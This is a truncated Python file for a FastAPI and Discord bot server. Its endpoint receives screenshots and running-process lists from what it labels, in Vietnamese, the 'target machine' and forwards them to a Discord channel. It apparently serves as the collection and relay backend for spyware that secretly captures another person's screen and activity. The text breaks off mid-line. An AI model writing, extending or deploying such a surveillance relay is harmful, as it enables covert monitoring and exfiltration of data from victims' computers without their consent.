import discord
from fastapi import FastAPI, UploadFile, File, Form
import uvicorn
import os
import asyncio

app = FastAPI()

# Cấu hình từ Environment Variables trên Render
TOKEN = os.getenv("BOT_TOKEN")
CHANNEL_ID = 1482250836108115968

intents = discord.Intents.default()
client = discord.Client(intents=intents)

@app.get("/")
def health_check():
    return {"status": "online"}

@app.post("/receive")
async def receive_data(processes: str = Form(...), file: UploadFile = File(...)):
    channel = client.get_channel(CHANNEL_ID)
    if not channel:
        return {"status": "error", "message": "Channel not found"}

    # Lưu ảnh tạm thời
    file_path = "capture.png"
    with open(file_path, "wb") as f:
        f.write(await file.read())

    # Gửi tin nhắn vào Discord Channel cụ thể
    embed = discord.Embed(title="🚨 REPORT TỪ MÁY ĐỐI TƯỢNG", color=0xFF0000)
    embed.add_field(name="Các tiến trình đang chạy:", value=f"
